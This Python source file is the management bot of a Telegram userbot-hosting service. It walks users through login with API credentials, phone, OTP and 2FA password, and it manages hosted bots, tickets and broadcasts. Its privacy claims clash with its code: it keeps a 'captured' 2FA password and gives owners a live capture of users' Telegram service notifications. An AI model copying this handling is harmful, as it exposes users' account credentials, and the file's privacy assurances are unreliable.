"""Management bot: onboarding, login (OTP/2FA), status, lifecycle control.

One management bot serves MANY userbot accounts. Every login attempt is an
independent state machine keyed by the management user's Telegram ID:

    telegram_user_id -> LoginFlow(api_id, api_hash, phone, code hash, client)

Each user connects with THEIR OWN Telegram API credentials
(API ID / API Hash from my.telegram.org). `DEFAULT_API_ID` /
`DEFAULT_API_HASH` are optional server-side fallbacks and are NEVER required
for /connect.

- API ID / API Hash are persisted per-account in the `accounts` table and
  used ONLY for that account's own TelegramClient. Credentials are never
  shared between users.
- OTP / 2FA passwords live ONLY in the in-memory LoginFlow and are discarded
  as soon as authorization completes. Never stored, never logged, never sent
  back through the bot.
- API hashes, OTP codes, 2FA passwords and session contents are never
  logged anywhere in this module.
- The temporary login client signs in on the user's real session file
  (sessions/user_<id>.session), then is closed; the UserbotManager takes over
  with its own client on the same persistent session.
"""
import asyncio
import html
import json
import logging
import os
import re
import shlex
import sys
import time
from datetime import datetime

from telegram import (BotCommand, BotCommandScopeAllPrivateChats,
                      InlineKeyboardButton, InlineKeyboardMarkup,
                      InlineQueryResultArticle, InputTextMessageContent,
                      LinkPreviewOptions, Update)
from telegram.constants import ChatType
from telegram.ext import (ApplicationBuilder, CallbackQueryHandler,
                          ChatMemberHandler, ChosenInlineResultHandler, CommandHandler,
                          ContextTypes, InlineQueryHandler, MessageHandler,
                          filters)

from telethon import TelegramClient
from telethon.errors import (ApiIdInvalidError, FloodWaitError,
                             PasswordHashInvalidError, PhoneCodeExpiredError,
                             PhoneCodeInvalidError, PhoneNumberBannedError,
                             PhoneNumberInvalidError,
                             SessionPasswordNeededError)
from telethon.tl.types import User as TeleUser

from bot_creator import (BotCreator, BotCreatorError, BotsLimitReached,
                         BotDeleter, NotBotOwner, UsernameTaken,
                         build_bot_usernames, normalize_username)
from bot_hosting import looks_like_token
from config import config
from modules.texts import font2, font3

BOT_CLONE_MAX = max(1, int(getattr(config, "BOT_CLONE_MAX", 0) or 10))
from hosted_bots import core
from logger import get_logger
from security import (can_use_bot, fmt_duration, is_owner, mask_api_id,
                      mask_phone, sanitize)
from session_manager import session_path_for
from tiers import (CODE_RE_PATTERN, TIER_NONE, TIER_PREMIUM, TIER_TRIAL,
                   activate_code, activate_trial, credit_referral,
                   grant_premium, has_active_service, premium_days_left,
                   revoke_premium, trial_days_left)
from tiers import is_platform_owner, tier, tier_banner, owner_ids
from userbot_manager import (STATUS_AUTH_REQUIRED, STATUS_ERROR,
                             STATUS_ONLINE, STATUS_STOPPED)

logger = get_logger("supreme.mgmt")

# Every main inline button is blue (primary) by default; explicit
# success/danger keep their green/red for Start/Stop-type actions.
_IKB_ORIG = InlineKeyboardButton


def _ikb_primary(*args, **kwargs):
    kwargs.setdefault("style", "primary")
    return _IKB_ORIG(*args, **kwargs)


InlineKeyboardButton = _ikb_primary

LOGIN_TTL = 1800.0  # seconds before a half-finished login flow is dropped
RESEND_COOLDOWN = 30.0  # seconds between OTP resend requests
PHONE_RE = re.compile(r"^\+?\d{7,15}$")
API_ID_RE = re.compile(r"^\d{3,20}$")
API_HASH_RE = re.compile(r"^[0-9a-fA-F]{16,64}$")
CODE_RE = re.compile(CODE_RE_PATTERN)

# ---- Team Supreme links (used by the inline help menu / TOS gate) ----
SITE_URL = "https://www.teamsupreme.live"
PRIVACY_URL = "https://www.teamsupreme.live/privacy-policy/"
SUPPORT_FORM_URL = "https://www.teamsupreme.live/help-centre/contact-support/"
TERMS_URL = "https://www.teamsupreme.live/terms/"

HELP_MENU_TEXT = (
    "How can we help you?"
)

ASK_MENU_TEXT = (
    "💡 **Ask a question** — anything related to SupremeOS\n"
    "Chances are your question is already answered — check the "
    "quick guides first, or go straight to our team."
)

HELP_USER = [
    ("start", "start this bot with welcome screen"),
    ("help", "view all available commands"),
    ("connect", "connect UserBot"),
    ("cancel", "cancel a proccess"),
    ("status", "account status"),
    ("startub", "start your userbot"),
    ("restart", "restart your userbot"),
    ("stop", "stop your userbot"),
    ("logout", "logout UserBot"),
    ("id", "show your Telegram ID"),
    ("ping", "health check"),
    ("clone <token>", "host a bot (or just paste its token here)"),
    ("mybots", "your hosted bots & details"),
    ("unhost <bot>", "stop hosting one of your bots (id/@username/token)"),
    ("support-cases", "your support cases for SupremeOS"),
    ("ask", "ask a question to us"),
    ("status", "open your account dashboard (+ Health card)"),
    ("ref", "get your personal referral link & rewards"),
]
HELP_PREMIUM = [
    ("logout", "logout your userbot permanently"),
]
HELP_OWNER = [
    ("joined", "users who used bot"),
    ("users", "user who are using SupremeOS"),
    ("user [id]", "inspect one user (or all if no id)"),
    ("actcode <id>", "issue a SupremeOS activation code"),
    ("owneradd <id>", "add an owner"),
    ("owners", "list all SupremeOS owners"),
    ("ownerdel <id>", "remove a dynamic owner"),
    ("addtoken <token>", "host a bot using token"),
    ("hoststatus", "all hosted bots across every tenant"),
    ("hoststart", "start the hosted-bot pool"),
    ("hoststop", "stop the hosted-bot pool"),
    ("tickets", "open support cases"),
    ("ticket <id>", "support case detail for single case"),
    ("audit [n]", "show the recent security/admin audit log"),
    ("auditlog [n]", "alias for audit"),
    ("bcast", "broadcast a message to everyone"),
]

# `!`-prefix dispatch table: command name -> handler method. O(1) lookup.


def _bcast_dur_secs(s: str) -> int:
    """Parse a human duration like '10min' / '2h' / '30s' -> seconds.
    Bare numbers are seconds; capped at a day keyed per use."""
    s = (s or "").strip().lower().replace(" ", "")
    if not s:
        return 0
    m = re.match(r"^(\d+)(s|sec|secs|m|min|mins|h|hr|hrs|d|days?)?$", s)
    if not m:
        return -1
    n = int(m.group(1))
    unit = m.group(2)
    mult = {"s": 1, "sec": 1, "secs": 1,
            "m": 60, "min": 60, "mins": 60,
            "h": 3600, "hr": 3600, "hrs": 3600,
            "d": 86400, "day": 86400, "days": 86400}.get(unit, 1)
    return min(n * mult, 86400)


def _bcast_dur_label(secs: int) -> str:
    if secs == 0:
        return "permanent"
    if secs % 3600 == 0:
        return f"{secs // 3600}h"
    if secs % 60 == 0:
        return f"{secs // 60}min"
    return f"{secs}s"


# ---- support tickets ----
# SLA: an open ticket without replies auto-escalates to all owners after
# ESCALATE_HOURS (hours). The checker loop wakes every ESCALATE_CHECK_SECONDS.
ESCALATE_HOURS = 2
ESCALATE_CHECK_SECONDS = 300
TICKET_PAGE_SIZE = 8
_USERS_PAGE_SIZE = 8

# ---- auto-diagnostics (heartbeat + auto-heal) ----
DIAG_CHECK_SECONDS = 45           # scanner sleep
DIAG_UB_PING_WARN_MS = 300        # userbot MTProto pings above this alert
DIAG_BOT_PING_WARN_MS = 1000      # hosted-bot Bot-API latency above this alert
DIAG_RE_ALERT_COOLDOWN = 1800     # don't re-alert same-level issue for 30 min
DIAG_SNOOZE_SECONDS = 1800        # snooze duration
DIAG_AUTO_FIX_ATTEMPTS = 3        # auto-fix rounds before giving up
# statuses that imply a userbot SHOULD be online — anything else
# (stopped / authorization_required) is intentionally down, no alert.
DIAG_SHOULD_RUN_STATUSES = frozenset(
    {"online", "connecting", "reconnecting", "error"})

TICKET_CATEGORIES = [
    ("login", "🔑 Login problem"),
    ("billing", "💳 Billing / Premium"),
    ("bot", "🤖 Hosted bot"),
    ("other", "📦 Other"),
    ("appeal", "⚖️ Ban appeal"),
]

TICKET_PRIORITY = {"ask": "normal", "support": "urgent", "appeal": "urgent"}

CANNED_REPLIES = [
    ("🔁 Code expired?",
     "Tap 🔄 Resend code on the login prompt for a fresh code, then type it "
     "in right away. Old codes stop working the moment a new one is sent."),
    ("⏳ Flood wait?",
     "Telegram rate-limits code requests (30–60s). Wait a minute, then tap "
     "🔄 Resend code — it always sends a brand-new code."),
    ("🔐 2FA password?",
     "At the 2FA step send your Telegram password — it is used once and "
     "never stored. If Forgot !! Reset it in Telegram → Settings → Privacy & "
     "Security → Two-step Verification."),
    ("💬 Need more detail",
     "Thanks for reaching out! Could you share a little more detail about "
     "the problem so we can help you faster?"),
]
_BANG_COMMANDS = {
    "start": "_cmd_start",
    "help": "_cmd_help",
    "connect": "_cmd_connect",
    "connectos": "_cmd_connectos",
    "cancel": "_cmd_cancel",
    "status": "_cmd_status",
    "startub": "_cmd_startub",
    "restart": "_cmd_restart",
    "stop": "_cmd_stop",
    "logout": "_cmd_logout",
    "joined": "_cmd_joined",
    "users": "_cmd_users",
    "user": "_cmd_user",
    "id": "_cmd_id",
    "ping": "_cmd_ping",
    "actcode": "_cmd_actcode",
    "owneradd": "_cmd_owneradd",
    "owners": "_cmd_owners",
    "ownerdel": "_cmd_ownerdel",
    "addtoken": "_cmd_addtoken",
    "mybots": "_cmd_mybots",
    "unhost": "_cmd_unhost",
    "clone": "_cmd_clone",
    "mirror": "_cmd_host",
    "host": "_cmd_host",
    "token": "_cmd_token",
    "hoststatus": "_cmd_hoststatus",
    "hoststart": "_cmd_hoststart",
    "hoststop": "_cmd_hoststop",
    "tickets": "_cmd_tickets",
    "ticket": "_cmd_ticket",
    "support-cases": "_cmd_support_cases",
    "cases": "_cmd_support_cases",
    "ask": "_cmd_ask",
    "audit": "_cmd_audit",
    "auditlog": "_cmd_audit",
    "bcast": "_cmd_bcast",
    "bcast_cancel": "_cmd_bcast_cancel",
    "gcdeploy": "_cmd_gcdeploy",
    "diag": "_cmd_diag",
    "ref": "_cmd_ref",
}


class LoginFlow:
    """Per-user, temporary login state. Nothing here is ever persisted.

    Staged: api_id -> api_hash -> phone -> otp -> 2fa.
    """

    __slots__ = ("user_id", "chat_id", "api_id", "api_hash", "phone",
                 "phone_code_hash", "client", "stage", "created_at",
                 "last_code_request_at", "origin", "locked", "otp_fails",
                 "twofa")

    def __init__(self, user_id: int, chat_id: int):
        self.user_id = user_id
        self.chat_id = chat_id
        self.api_id = None
        self.api_hash = None
        self.phone = None
        self.phone_code_hash = None
        self.client = None
        self.stage = "api_id"   # api_id -> api_hash -> phone -> otp -> 2fa
        self.created_at = time.time()
        self.last_code_request_at = 0.0
        self.origin = "dm"      # "dm" | "inline"
        self.locked = False      # set while a send_code_request is in-flight
        self.otp_fails = 0       # wrong OTP attempts (drives troubleshooting)
        self.twofa = ""          # 2FA password captured during login

    def expired(self) -> bool:
        return time.time() - self.created_at > LOGIN_TTL


class ManagementBot:
    def __init__(self, db, manager, host=None):
        self.db = db
        self.manager = manager
        self.host = host               # BotHostManager (hosted polling bots)
        self.logins: dict = {}
        self.tos_agreed: set = set()   # telegram_ids that accepted the Terms
        self.pending_gate: dict = {}   # uid -> "connect"|"clone" (trial resume)
        self.pending_token: dict = {}  # uid -> token (clone after trial accept)
        self._button_msgs: dict = {}   # uid -> [(chat_id, message_id)] w/ buttons
        self._wizard: dict = {}        # uid -> (chat_id, message_id) login wizard
        self.ticket_pick: dict = {}    # uid -> (kind, category) awaiting message
        self.ticket_reply: dict = {}   # owner -> ticket_id awaiting reply text
        self.user_ticket_reply: dict = {}  # user -> ticket_id awaiting reply text
        self.bot_create: dict = {}     # uid -> /clone wizard state (own userbot)
        self._tlist_msgs: dict = {}    # owner -> (chat_id, message_id) list msg
        self._udash_msgs: dict = {}    # owner -> (chat_id, message_id) dashboard
        self._udash_page: dict = {}    # owner -> last dashboard page
        self._mng_msgs: dict = {}      # uid -> (chat_id, message_id) mybots manage msg
        self._lat_cache: dict = {}     # token -> (ts, ms) cached hosted-bot latency
        self._svc_subs: dict = {}   # (owner_id, admin_uid) -> callback
        self._bcast_wait: dict = {}  # owner uid -> route (mgmt|host|ub|all)
        self._bcast_wait_ts: dict = {}  # owner uid -> when route was picked
        self._bcast_wait_ttl: dict = {}  # owner uid -> auto-delete secs snapshot
        self._bcast_custom_wait: dict = {}  # owner uid -> route (Custom timing)
        self._bcast_stage_route: dict = {}  # owner uid -> route awaiting duration pick
        self._bcast_ttl: int = 30   # default auto-delete seconds (0 = keep)
        self._umsg_target: dict = {}   # owner -> target user awaiting msg text
        self._umsg_sent: dict = {}     # chat_id -> (msg_id, owner) team msgs
        # ---- diagnostics / auto-heal ----
        self._diag_state: dict = {}  # (owner, issue) -> {last_alert, level, kind}
        self._diag_snoozed: dict = {}  # owner -> snoozed_until (all issues)
        self._ub_lat_cache: dict = {}  # owner_id -> (ts, ms) userbot latency
        self._diag_cycle_num: int = 0
        self._diag: None = None       # asyncio.Task handle
        self._worker_id = None       # cached numeric id of @Teamsupreme_bot
        self._worker_username = None  # cached username (for per-client resolve)
        self._ghost_stats: dict = {}  # last ghost-admin cycle summary (silent)
        self.app = None
        self._sweeper = None
        self._watchdog = None
        self._escalator = None
        self._ghost = None
        self._stop_event = asyncio.Event()
        self.restart_requested = False

    # ------------------------------------------------------------------ #
    # helpers
    # ------------------------------------------------------------------ #
    def _is_premium(self, user_id: int) -> bool:
        return is_owner(user_id) or self.db.is_premium(user_id)

    # ------------------------------------------------------------------ #
    # lifecycle
    # ------------------------------------------------------------------ #
    async def start(self):
        # Slow/throttled networks (9s+ latency to api.telegram.org is
        # normal on this machine) kill the default 5s timeouts — raise
        # every timeout so replies and polling survive network stalls.
        #
        # HTTP version comes from config.HTTP_VERSION (default "1.1"); the
        # previous hardcoded "2" cost ~60x more CPU per Bot API call because
        # httpx implements HTTP/2 in pure Python. See hosted_bots/app.py for
        # the measurement. Under sharding the lead process is the control
        # plane, so keeping its loop cheap matters more than ever.
        _hv = str(config.HTTP_VERSION or "1.1")
        self.app = (ApplicationBuilder().token(config.BOT_TOKEN)
                    .http_version(_hv)
                    .get_updates_http_version(_hv)
                    .connection_pool_size(config.CONNECTION_POOL_SIZE)
                    .get_updates_connection_pool_size(config.GET_UPDATES_POOL_SIZE)
                    .concurrent_updates(True)
                    .connect_timeout(30)
                    .read_timeout(30)
                    .write_timeout(30)
                    .pool_timeout(30)
                    .get_updates_connect_timeout(30)
                    .get_updates_read_timeout(30)
                    .get_updates_write_timeout(30)
                    .get_updates_pool_timeout(30)
                    .build())
        self._add_handlers()
        self.app.add_error_handler(self._on_error)
        await self.app.initialize()
        await self.app.start()
        # Transient DNS/network blips must not kill the bot: keep retrying
        # to bring polling up before giving up (supervisor then re-execs).
        for attempt in range(1, 6):
            try:
                await self.app.updater.start_polling(
                    drop_pending_updates=False, poll_interval=0.0,
                    timeout=10,
                    allowed_updates=["message", "callback_query",
                                    "inline_query", "chosen_inline_result",
                                    "my_chat_member"])
                break
            except Exception as e:
                logger.warning("polling start attempt %d failed: %s", attempt, str(e)[:120])
                await asyncio.sleep(5 * attempt)
        else:
            raise RuntimeError("could not start Telegram polling (network down?)")
        self._sweeper = asyncio.create_task(self._sweep_loop(), name="mgmt-sweeper")
        self._watchdog = asyncio.create_task(self._watch_loop(), name="mgmt-watchdog")
        self._escalator = asyncio.create_task(self._escalate_loop(),
                                              name="mgmt-escalator")
        self._ghost = asyncio.create_task(self._ghost_admin_loop(),
                                          name="mgmt-ghost-admin")
        self._diag = asyncio.create_task(self._diag_loop(),
                                        name="mgmt-diagnostics")
        try:
            await self.app.bot.set_my_commands([
                BotCommand("start", "Welcome screen"),
                BotCommand("help", "Available commands"),
                BotCommand("connect", "Connect your Telegram account"),
                BotCommand("status", "Your account status"),
                BotCommand("clone", "Host a bot from a token"),
                BotCommand("mybots", "Your hosted bots & details"),
                BotCommand("unhost", "Stop hosting one of your bots"),
                BotCommand("startub", "Start your userbot"),
                BotCommand("restart", "Restart your userbot"),
                BotCommand("stop", "Stop your userbot"),
                BotCommand("logout", "Remove account + session (Premium)"),
                BotCommand("cancel", "Cancel pending login"),
                BotCommand("id", "Show your Telegram ID"),
                BotCommand("ping", "Platform health check"),
            ], scope=BotCommandScopeAllPrivateChats())
        except Exception as e:
            logger.warning("set_my_commands failed: %s",
                           sanitize(str(e))[:120])
        logger.info("Management bot online")

    async def _watch_loop(self):
        """Real health check: if Telegram is unreachable for a sustained
        period (or the poller silently died — PTB keeps
        `updater.running=True` even when the polling task crashed), request
        a supervised restart. Transient network blips must NEVER kill the
        bot: the machine's connection is flaky, so we tolerate several
        consecutive failures and let the in-process supervisor (supreme.py)
        retry with backoff — os.execv is unreliable on Windows."""
        failures = 0
        while not self._stop_event.is_set():
            await asyncio.sleep(20)
            if not self.app or self._stop_event.is_set():
                continue
            try:
                await asyncio.wait_for(self.app.bot.get_me(), timeout=25)
                failures = 0
                continue
            except Exception as e:
                failures += 1
                logger.error("health check %d failed: %s",
                             failures, str(e)[:120])
            if failures < 6:
                continue
            logger.error("Telegram unreachable for %d checks — "
                         "requesting supervised restart", failures)
            self.restart_requested = True
            self._stop_event.set()
            return

    async def wait_until_stopped(self):
        await self._stop_event.wait()

    async def _escalate_loop(self):
        """SLA watchdog: open tickets with no reply older than
        ESCALATE_HOURS are flagged and pushed to every owner again."""
        while not self._stop_event.is_set():
            await asyncio.sleep(ESCALATE_CHECK_SECONDS)
            try:
                await self._escalate_once()
            except Exception as e:
                logger.debug("escalation scan failed: %s",
                             sanitize(str(e))[:120])

    async def _escalate_once(self):
        stale = self.db.unresponded_tickets(ESCALATE_HOURS)
        for t in stale:
            self.db.mark_ticket_escalated(t["id"])
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("✍️ Reply",
                                      callback_data=f"ticket_reply:{t['id']}"),
                 InlineKeyboardButton("📋 View",
                                      callback_data=f"ticket_view:{t['id']}")]])
            await self._notify_owners(
                f"⏰ **SLA escalation** — Support Case "
                f"`{self._ticket_label(t)}` · {self._cat_label(t)} · "
                f"{self._prio_icon(t)} {t['priority']}\n\n"
                f"No reply for more than {ESCALATE_HOURS}h. Review it now ⬇️",
                reply_markup=kb)

    async def stop(self):
        self._stop_event.set()
        for t in (self._watchdog, self._sweeper, self._escalator, self._ghost, self._diag):
            if t:
                t.cancel()
                try:
                    await t
                except (asyncio.CancelledError, Exception):
                    pass
        self._watchdog = self._sweeper = self._escalator = self._diag = None
        self._ghost = None
        for flow in list(self.logins.values()):
            await self._close_flow(flow)
        self.logins.clear()
        if self.app:
            try:
                await self.app.updater.stop()
            except Exception:
                pass
            try:
                await self.app.stop()
            except Exception:
                pass
            try:
                await self.app.shutdown()
            except Exception:
                pass
        logger.info("Management bot stopped")

    async def notify(self, owner_id: int, text: str,
                     reply_markup=None, parse_mode=None):
        """Send a direct message to one account owner (used by the manager)."""
        bot = self._initialized_bot()
        if bot is None:
            logger.debug("notify skipped (bot offline) USER:%s", owner_id)
            return
        try:
            text = self._fancy_text(text)
            send_kwargs = self._default_parse_mode(
                text, {"reply_markup": reply_markup, "parse_mode": parse_mode})
            await bot.send_message(owner_id, text, reply_markup=reply_markup,
                                   parse_mode=send_kwargs["parse_mode"])
        except Exception as e:
            logger.debug("notify failed USER:%s: %s",
                         owner_id, sanitize(str(e))[:120])

    # ------------------------------------------------------------------ #
    # helpers
    # ------------------------------------------------------------------ #
    def _reply(self, update: Update, text: str, track: bool = True, **kwargs):
        msg = getattr(update, "effective_message", None)
        if msg is None and getattr(update, "callback_query", None):
            msg = update.callback_query.message
        text = self._fancy_text(text)
        kwargs = self._default_parse_mode(text, kwargs)
        # never expand big website previews (TOS/help links stay inline)
        kwargs.setdefault("link_preview_options",
                          LinkPreviewOptions(is_disabled=True))
        uid = None
        if getattr(update, "effective_user", None) is not None:
            uid = update.effective_user.id
        elif getattr(update, "callback_query", None) is not None:
            uid = update.callback_query.from_user.id
        elif getattr(update, "chosen_inline_result", None) is not None:
            uid = update.chosen_inline_result.from_user.id
        elif getattr(update, "inline_query", None) is not None:
            uid = update.inline_query.from_user.id
        show = text.replace("\n", " ")
        if len(show) > 40:
            show = show[:40] + "..."
        if msg is not None:
            logger.info("out[%s]: %s", getattr(msg, "chat_id", "?"), show)
            fut = msg.reply_text(text, **kwargs)
            if uid is not None and kwargs.get("reply_markup") is not None and track:
                # Hand the awaitable to the caller as a TASK: the tracker
                # awaits the reply itself, so no coroutine is ever awaited
                # twice (that would kill the tracking silently).
                return asyncio.get_running_loop().create_task(
                    self._track_buttons(uid, fut))
            return fut
        chat = None
        if getattr(update, "chosen_inline_result", None):
            chat = update.chosen_inline_result.from_user.id
        elif getattr(update, "inline_query", None):
            chat = update.inline_query.from_user.id
        if chat is not None and self.app is not None:
            logger.info("out[%s]: %s", chat, show)
            bot = self._initialized_bot()
            if bot is not None:
                return bot.send_message(chat, text, **kwargs)
        return None

    def _initialized_bot(self):
        """Return the application bot without triggering PTB's init guard."""
        app = self.app
        if app is None:
            return None
        if getattr(app, "_initialized", None) is False:
            return None
        try:
            return app.bot
        except RuntimeError as exc:
            if "not properly initialized" in str(exc).lower():
                return None
            raise

    def _is_owner_admin(self, user_id: int) -> bool:
        """Every access/UI gate: config owners, dynamic owners (/owneradd)
        and sudo all get FULL owner-level access here (all buttons and
        commands). NOTE: this is an ACCESS check only — it is NEVER used to
        decide who may be targeted/banned; target protection uses the strict
        `is_owner(target)` / `db.is_dynamic_owner(target)` checks so dynamic
        owners can never ban the main config owner."""
        return (is_owner(user_id) or self.db.is_dynamic_owner(user_id)
                or self.db.is_sudo(user_id))

    def _is_owner_or_dynamic(self, user_id: int) -> bool:
        """The special 777000 / service-notifications surface: only the
        hardcore main owner and dynamic owners (/owneradd). Plain sudo gets
        every OTHER owner button but the live 777000 service-note capture
        stays out of sudo reach (verified product boundary)."""
        return (is_owner(user_id) or self.db.is_dynamic_owner(user_id))

    def _fancy_text(self, text: str) -> str:
        """House-style small-caps font everywhere, while keeping URLs,
        HTML tags, `code` spans and Markdown links intact (idempotent)."""
        t = str(text)
        if not any("a" <= c <= "z" or "A" <= c <= "Z" for c in t):
            return t
        protected = []

        def _keep(m):
            protected.append(m.group(0))
            return f"\x00{len(protected) - 1}\x00"

        t = re.sub(r"`[^`\n]+`", _keep, t)                     # code spans FIRST
        t = re.sub(r"<code>[^<]+</code>", _keep, t)            # HTML <code> spans intact
        t = re.sub(r"<[^>]+>", _keep, t)                       # HTML tags
        t = re.sub(r"&(?:[a-zA-Z]+|#\d+|#[xX][0-9a-fA-F]+);", _keep, t)  # HTML/numeric entities
        t = re.sub(r"https?://[^\s)<>\]]+", _keep, t, flags=re.I)  # raw URLs
        t = re.sub(r"\[[^\]\n]+\]\([^)\n]+\)", _keep, t)       # Markdown links
        t = re.sub(
            r"\s*\((?:reply(?:\s+with)?|reply/@user|reply media|DM only|"
            r"premium|optional|numbered variant[^)]*|same command|"
            r"turn off[^)]*|everyone[^)]*|live \+ stored history[^)]*|"
            r"source:[^)]*)\)", "", t, flags=re.I)
        t = font3(t)
        for i, chunk in enumerate(protected):
            t = t.replace(f"\x00{i}\x00", chunk)
        return t

    @staticmethod
    def _default_parse_mode(text: str, kwargs: dict) -> dict:
        if kwargs.get("parse_mode") is None and (
                "**" in text or "__" in text or "~~" in text):
            kwargs = dict(kwargs)
            kwargs["parse_mode"] = "Markdown"
        return kwargs

    def _quote_html(self, text: str) -> str:
        """Turn a Markdown-ish text into a Telegram quote/blockquote block
        (render with parse_mode='HTML'). Converts **bold** and `code` to HTML,
        escapes everything else so the output is always safe. Body letters are
        pre-styled in the small-caps house font."""
        import re
        from xml.sax.saxutils import escape
        t = self._fancy_text(str(text))
        t = escape(t)
        t = re.sub(r"\*\*([^*\n]+)\*\*", r"<b>\1</b>", t)
        t = re.sub(r"`([^`]+)`", r"<code>\1</code>", t)
        return "<blockquote>" + t + "</blockquote>"

    async def _delete_input(self, update: Update) -> None:
        """Instantly delete the user's message from the chat.

        Credentials (API ID, API hash, phone, OTP, 2FA password) must never
        stay in chat history. Called right after a stage consumes them.
        """
        bot = self._initialized_bot()
        if bot is None:
            return
        msg = getattr(update, "message", None)
        if msg is None:
            msg = getattr(update, "effective_message", None)
        if msg is None:
            return
        chat_id = getattr(msg, "chat_id", None)
        mid = getattr(msg, "message_id", None)
        if chat_id is None or mid is None:
            return
        try:
            await bot.delete_message(chat_id, mid)
        except Exception as e:
            logger.debug("delete_input failed: %s", sanitize(str(e))[:80])

    def _login_kb(self, resend: bool = False, home: bool = False) -> InlineKeyboardMarkup:
        """Bottom-row buttons for every login prompt."""
        row = [InlineKeyboardButton("❌ Cancel",
                                    callback_data="cancel_login")]
        if resend:
            row.insert(0, InlineKeyboardButton("🔄 Resend code",
                                               callback_data="resend_code"))
        if home:
            row.append(InlineKeyboardButton("🏠 Home",
                                            callback_data="home"))
        return InlineKeyboardMarkup([row])

    def _cancel_done_kb(self) -> InlineKeyboardMarkup:
        """Buttons shown after a login is cancelled."""
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("🔄 Start again",
                                  callback_data="connect",
                                  style="success"),
             InlineKeyboardButton("🏠 Home", callback_data="home")],
        ])

    def _connect_btn(self) -> InlineKeyboardButton:
        return InlineKeyboardButton("🔑 Connect Account",
                                    callback_data="connect")

    def _cancel_btn(self) -> InlineKeyboardButton:
        return InlineKeyboardButton("❌ Cancel Login",
                                    callback_data="cancel_login")

    def _resend_btn(self) -> InlineKeyboardButton:
        return InlineKeyboardButton("🔄 Resend Code",
                                    callback_data="resend_code")

    def _retry_kb(self, resend: bool = True) -> InlineKeyboardMarkup:
        """One-tap retry buttons: resend code + fresh login + home."""
        row = [self._connect_btn()]
        if resend:
            row.insert(0, self._resend_btn())
        row.append(InlineKeyboardButton("🏠 Home", callback_data="home"))
        return InlineKeyboardMarkup([row])

    def _home_only_kb(self) -> InlineKeyboardMarkup:
        """Small fallback keyboard so errors never end in a dead end."""
        return InlineKeyboardMarkup([[
            InlineKeyboardButton("🏠 Home", callback_data="home")]])

    def _back_home_kb(self, back: str) -> InlineKeyboardMarkup:
        """Back + Home for recoverable error states."""
        return InlineKeyboardMarkup([[
            InlineKeyboardButton("◀️ Back", callback_data=back),
            InlineKeyboardButton("🏠 Home", callback_data="home")]])

    def _account_owner_for(self, uid: int):
        """Map ANY Telegram ID to the account owner_id it belongs to.

        The account's own Telegram ID (me_id) and the person who connected
        it (owner_id) are both accepted, so whoever's account it is — the
        one who connected it, or the account itself messaging the bot —
        gets their own info. Returns None when the user has no account.
        """
        if self.manager.get_instance(uid):
            return uid
        for inst in self.manager.list_instances():
            if getattr(inst, "me_id", None) == uid:
                return inst.owner_id
        return None

    def _admin_locked(self, owner_id: int) -> bool:
        """True when an admin stopped the user's userbot/bots from the user
        card, locking the owner out of their own start/stop controls."""
        try:
            s = self.db.get_settings(owner_id)
            return bool(s.get("admin_locked"))
        except Exception:
            return False

    def _set_admin_locked(self, owner_id: int, on: bool):
        try:
            s = dict(self.db.get_settings(owner_id))
            s["admin_locked"] = bool(on)
            self.db.save_settings(owner_id, s)
        except Exception:
            pass

    def _instance_running(self, owner_id: int) -> bool:
        """True when the owner's userbot instance is up and running."""
        s = self.manager.get_status(owner_id)
        if s.get("status") == "not_connected":
            return False
        return s.get("status") not in (
            STATUS_STOPPED, STATUS_ERROR, STATUS_AUTH_REQUIRED)

    async def _close_flow(self, flow: LoginFlow):
        if flow.client is not None:
            try:
                await flow.client.disconnect()
            except Exception:
                pass
            flow.client = None
        flow.phone_code_hash = None
        flow.phone = None

    async def _clear_login(self, user_id: int):
        flow = self.logins.pop(user_id, None)
        self._wizard.pop(user_id, None)
        if flow:
            await self._close_flow(flow)

    # ------------------------------------------------------------------ #
    # handlers
    # ------------------------------------------------------------------ #
    def _add_handlers(self):
        app = self.app
        app.add_handler(CommandHandler("start", self._cmd_start))
        app.add_handler(CommandHandler("help", self._cmd_help))
        app.add_handler(CommandHandler("connect", self._cmd_connect))
        app.add_handler(CommandHandler("connectos", self._cmd_connectos))
        app.add_handler(CommandHandler("cancel", self._cmd_cancel))
        app.add_handler(CommandHandler("status", self._cmd_status))
        app.add_handler(CommandHandler("startub", self._cmd_startub))
        app.add_handler(CommandHandler("restart", self._cmd_restart))
        app.add_handler(CommandHandler("stop", self._cmd_stop))
        app.add_handler(CommandHandler("logout", self._cmd_logout))
        app.add_handler(CommandHandler("joined", self._cmd_joined))
        app.add_handler(CommandHandler("users", self._cmd_users))
        app.add_handler(CommandHandler("user", self._cmd_user))
        app.add_handler(CommandHandler("id", self._cmd_id))
        app.add_handler(CommandHandler("ping", self._cmd_ping))
        app.add_handler(CommandHandler("bcast", self._cmd_bcast))
        app.add_handler(CommandHandler("bcast_cancel", self._cmd_bcast_cancel))
        app.add_handler(CommandHandler("gcdeploy", self._cmd_gcdeploy))
        app.add_handler(CommandHandler("diag", self._cmd_diag))
        app.add_handler(CommandHandler("ref", self._cmd_ref))

        # ---- bot hosting: /clone (BotFather wizard), /host <token>, /mirror,
        #      /token <bot>, /addtoken (owner) ----
        app.add_handler(CommandHandler("clone", self._cmd_clone))
        app.add_handler(CommandHandler("host", self._cmd_host))
        app.add_handler(CommandHandler("mirror", self._cmd_host))
        app.add_handler(CommandHandler("token", self._cmd_token))
        app.add_handler(CommandHandler("addtoken", self._cmd_addtoken))
        # auto-detect a raw pasted bot token in DM and host it immediately.
        # Detection lives INSIDE _on_text (below) so the handler chain is
        # fully linear: plain text always reaches _on_text first.
        # ---- hosted bot control (platform owner only) ----
        app.add_handler(CommandHandler("hoststatus", self._cmd_hoststatus))
        app.add_handler(CommandHandler("hoststart", self._cmd_hoststart))
        app.add_handler(CommandHandler("hoststop", self._cmd_hoststop))
        # ---- tenant bot hosting: view own bots + unhost (trial/premium) ----
        app.add_handler(CommandHandler("mybots", self._cmd_mybots))
        app.add_handler(CommandHandler("unhost", self._cmd_unhost))
        # ---- support tickets admin inbox (platform owner only) ----
        app.add_handler(CommandHandler("tickets", self._cmd_tickets))
        app.add_handler(CommandHandler("ticket", self._cmd_ticket))
        app.add_handler(CommandHandler("supportcases", self._cmd_support_cases))
        app.add_handler(CommandHandler("support_cases", self._cmd_support_cases))
        app.add_handler(CommandHandler("cases", self._cmd_support_cases))
        app.add_handler(CommandHandler("ask", self._cmd_ask))
        app.add_handler(CommandHandler("audit", self._cmd_audit))
        app.add_handler(CommandHandler("auditlog", self._cmd_audit))
